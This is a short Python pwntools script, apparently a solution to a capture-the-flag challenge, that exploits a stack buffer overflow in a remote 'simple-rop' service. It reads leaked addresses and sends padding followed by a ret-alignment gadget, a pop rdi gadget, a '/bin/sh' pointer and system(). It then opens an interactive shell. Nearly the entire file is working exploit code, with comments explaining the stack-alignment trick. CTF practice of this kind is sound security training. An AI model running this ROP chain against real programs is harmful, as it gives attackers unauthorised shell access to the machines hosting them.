#!/usr/bin/env python3
from pwn import *

# Connection
HOST = 'svtctf.m0lecon.it'
PORT = 13495

io = remote(HOST, PORT)

my_data = io.recv(timeout=2).decode()

print(my_data)

addrs = my_data.split("\n")

print(addrs)

system_address = p64(int(addrs[1], 16))
shell_address = p64(int(addrs[2], 16))
gadget = p64(0x00000000004011a5)    # gadget (ROPgadget --binary simple-rop --depth 12 > gadgets.txt) pop rdi ; ret
ret = p64(0x00000000004011a6)       # ret gadget before your ROP chain to fix stack alignment issues, specifically for x86-64 systems. 
                                    # On x86-64 Linux, the System V ABI requires the stack to be 16-byte aligned before a call instruction. 
                                    # When system() is called, it expects RSP to be aligned to a 16-byte boundary (i.e., RSP % 16 == 0). 
                                    # Thanks to that ret the stack will be aligned and the function system can be called without causing a segmentation fault

payload = b"A" * 0x70  
payload += b"B" * 0x8
payload += ret
payload += gadget
payload += shell_address
payload += system_address



# Send prediction
io.sendline(payload)

# Get result
io.interactive()

io.close()
